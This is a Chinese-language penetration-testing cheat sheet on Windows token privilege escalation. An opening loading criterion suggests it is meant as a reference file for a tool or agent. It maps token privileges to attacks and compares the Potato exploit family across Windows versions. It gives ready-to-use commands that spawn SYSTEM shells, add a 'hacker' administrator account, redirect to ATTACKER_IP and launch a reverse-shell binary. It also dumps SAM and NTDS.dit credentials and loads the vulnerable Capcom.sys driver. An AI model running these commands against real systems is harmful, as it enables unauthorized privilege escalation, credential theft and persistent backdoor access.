# 令牌操纵与 Potato 家族详细对比

> **加载判据**：当需要深入了解 Potato 漏洞利用选择、令牌权限前置条件、操作系统版本矩阵与协议层细节时加载本文。
## 1. TOKEN 权限速成

### 权限 → 攻击映射

| 令牌权限 | 攻击向量 | 工具 |
|---|---|---|
| `SeImpersonatePrivilege` | 模拟任何提交给你的令牌 → Potato 系列漏洞利用 | 所有 Potato 变体 |
| `SeAssignPrimaryTokenPrivilege` | 为新进程分配令牌 → 创建 SYSTEM 进程 | TokenManipulation、Potato 变体 |
| `SeDebugPrivilege` | 打开任意进程 → 注入/转储 SYSTEM 进程 | Mimikatz、procdump |
| `SeBackupPrivilege` | 忽略 DACL 读取任意文件 → 提取 SAM/SYSTEM/NTDS | reg save、robocopy /b |
| `SeRestorePrivilege` | 忽略 DACL 写入任意文件 → DLL 劫持、服务二进制 | copy/move 到受限路径 |
| `SeTakeOwnershipPrivilege` | 取得任意安全对象的所有权 | takeown、icacls |
| `SeLoadDriverPrivilege` | 加载内核驱动 → 内核级漏洞利用 | Capcom.sys 利用链 |
| `SeManageVolumePrivilege` | 卷操作 → 任意文件读写 | 通过卷影副本（VSS）利用 |

### 令牌模拟的工作原理

```
1. 攻击者（服务账户）创建命名管道 / COM 服务器
2. SYSTEM 级进程连接（被诱骗或自然连接）
3. 攻击者调用 ImpersonateNamedPipeClient() 或类似函数
4. 攻击者线程此时以 SYSTEM 令牌运行
5. 使用 CreateProcessWithTokenW() 派生 SYSTEM shell
```## 2. POTATO 家族演进

### 时间线与动机

```
2016: Hot Potato     — NBNS 欺骗 + WPAD + NTLM 中继（已修补）
2018: JuicyPotato    — 使用自定义 CLSID 的 COM/DCOM 激活
2019: RoguePotato    — 面向 Server2019 的 OXID 解析器重定向
2020: PrintSpoofer   — 通过 Print Spooler 服务的命名管道
2021: SweetPotato    — 组合多种诱骗技术
2022: GodPotato      — 直接走 DCOM RPCSS，广泛的操作系统支持
2023: EfsPotato      — 通过 EFS RPC 命名管道捕获令牌
```## 3. 详细对比矩阵

| 特性 | JuicyPotato | RoguePotato | PrintSpoofer | SweetPotato | GodPotato | EfsPotato |
|---|---|---|---|---|---|---|
| **所需权限** | SeImpersonate/SeAssignPrimary | SeImpersonate | SeImpersonate | SeImpersonate | SeImpersonate | SeImpersonate |
| **Win7** | 是 | 否 | 否 | 部分 | 否 | 否 |
| **Win8/8.1** | 是 | 否 | 否 | 部分 | 是 | 否 |
| **Win10（1809-）** | 是 | 否 | 是 | 是 | 是 | 是 |
| **Win10（1903+）** | 否（已修补） | 是 | 是 | 是 | 是 | 是 |
| **Win11** | 否 | 是 | 是 | 是 | 是 | 是 |
| **Server 2012/R2** | 是 | 否 | 否 | 部分 | 是 | 否 |
| **Server 2016** | 是 | 否 | 是 | 是 | 是 | 是 |
| **Server 2019** | 否（已修补） | 是 | 是 | 是 | 是 | 是 |
| **Server 2022** | 否 | 是 | 是 | 是 | 是 | 是 |
| **协议** | DCOM（CLSID） | OXID 重定向 | 命名管道（Spooler） | COM + Spooler + EFS | DCOM RPCSS | EFS RPC |
| **外部条件** | 可用的 CLSID 列表 | 需重定向 135 端口 | Print Spooler 运行中 | 无特殊要求 | 无 | EFS 服务 |
| **检测风险** | 中 | 中-高 | 低 | 低-中 | 低 | 低 |
| **复杂度** | 需要找到 CLSID | 需要网络重定向 | 简单 | 简单 | 简单 | 简单 |
## 4. 工具用法 — 命令参考

### JuicyPotato

```cmd
# 列出适用于该 OS 版本的有效 CLSID（来自 juicy-potato GitHub）
# https://github.com/ohpe/juicy-potato/tree/master/CLSID

JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c whoami > C:\temp\out.txt" -t * -c {CLSID}

# 常见 CLSID：
# {4991d34b-80a1-4291-83b6-3328366b9097}  Windows 10
# {e60687f7-01a1-40aa-86ac-db1cbf673334}  Server 2016
```

### RoguePotato

```cmd
# 在攻击机：重定向 OXID 解析（135 端口）
socat tcp-listen:135,reuseaddr,fork tcp:TARGET:9999

# 在目标机上：
RoguePotato.exe -r ATTACKER_IP -l 9999 -e "cmd.exe /c whoami"
```

### PrintSpoofer

```cmd
# 交互式 SYSTEM shell
PrintSpoofer64.exe -i -c cmd.exe

# 以 SYSTEM 执行命令
PrintSpoofer64.exe -c "cmd /c net user hacker P@ss! /add"

# 可从服务上下文（IIS、MSSQL）中使用
```

### SweetPotato

```cmd
# 自动选择最佳技术
SweetPotato.exe -e EfsRpc -p C:\temp\rev.exe
SweetPotato.exe -e PrintSpoofer -p cmd.exe -a "/c whoami"

# 可选技术：WinRM、EfsRpc、PrintSpoofer
```

### GodPotato

```cmd
# 现代系统兼容性最广
GodPotato.exe -cmd "cmd /c whoami"
GodPotato.exe -cmd "cmd /c net localgroup administrators hacker /add"

# .NET 版本要求：提供 .NET 2.0 / 3.5 / 4.x 各变体
```## 5. SeBackupPrivilege 利用

```cmd
# 方法 1：导出注册表配置单元
reg save HKLM\SAM C:\temp\SAM
reg save HKLM\SYSTEM C:\temp\SYSTEM
reg save HKLM\SECURITY C:\temp\SECURITY
# 传输到攻击机 → secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL

# 方法 2：带备份标志的 robocopy
robocopy /b C:\Windows\NTDS C:\temp ntds.dit
# 然后用 secretsdump 提取
```

### PowerShell 方式

```powershell
# 导入备份权限所需的 DLL 方法
# 先 Set-SeBackupPrivilege，再复制 NTDS.dit
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
Set-SeBackupPrivilege
Copy-FileSeBackupPrivilege "C:\Windows\NTDS\ntds.dit" "C:\temp\ntds.dit"
```## 6. SeLoadDriverPrivilege 利用

```
1. 编译或获取一个存在漏洞的已签名驱动（例如 Capcom.sys）
2. 创建注册表键：HKCU\System\CurrentControlSet\MyDriver
   - 将 ImagePath 设为 \\?\C:\temp\Capcom.sys
   - 将 Type 设为 1
3. 调用 NtLoadDriver() 加载该驱动
4. 利用该易受攻击驱动实现内核代码执行
5. 借助内核访问权限窃取 SYSTEM 令牌
```

```cmd
# 使用 EoPLoadDriver
EoPLoadDriver.exe System\CurrentControlSet\MyDriver C:\temp\Capcom.sys
# 然后用 ExploitCapcom.exe 以 SYSTEM 执行命令
ExploitCapcom.exe cmd.exe
```## 7. POTATO 选择决策树

```
拥有 SeImpersonatePrivilege？
│
├── 是什么 OS 版本？
│   │
│   ├── Windows 7 / Server 2008R2
│   │   └── JuicyPotato（为该 OS 寻找有效 CLSID）
│   │
│   ├── Windows 8/8.1 / Server 2012/2012R2
│   │   ├── JuicyPotato（首选）
│   │   └── GodPotato（若 JP 失败）
│   │
│   ├── Windows 10 (1607-1809) / Server 2016
│   │   ├── PrintSpoofer（若 Spooler 运行）
│   │   ├── JuicyPotato（寻找 CLSID）
│   │   └── GodPotato
│   │
│   ├── Windows 10 (1903+) / Server 2019
│   │   ├── PrintSpoofer（若 Spooler 运行）
│   │   ├── GodPotato（推荐）
│   │   ├── RoguePotato（若你能控制 135 端口重定向）
│   │   └── SweetPotato（自动选择）
│   │
│   └── Windows 11 / Server 2022
│       ├── GodPotato（推荐 — 兼容性最广）
│       ├── PrintSpoofer（若 Spooler 运行）
│       └── SweetPotato（备选）
│
├── Print Spooler 服务在运行？
│   ├── 是 → PrintSpoofer（最快、最干净）
│   └── 否 → GodPotato 或 RoguePotato
│
└── 全部失败？
    ├── 检查 EFS 服务是否运行 → EfsPotato
    ├── 尝试 SweetPotato（轮换多种技术）
    └── 考虑手动进行命名管道模拟
```
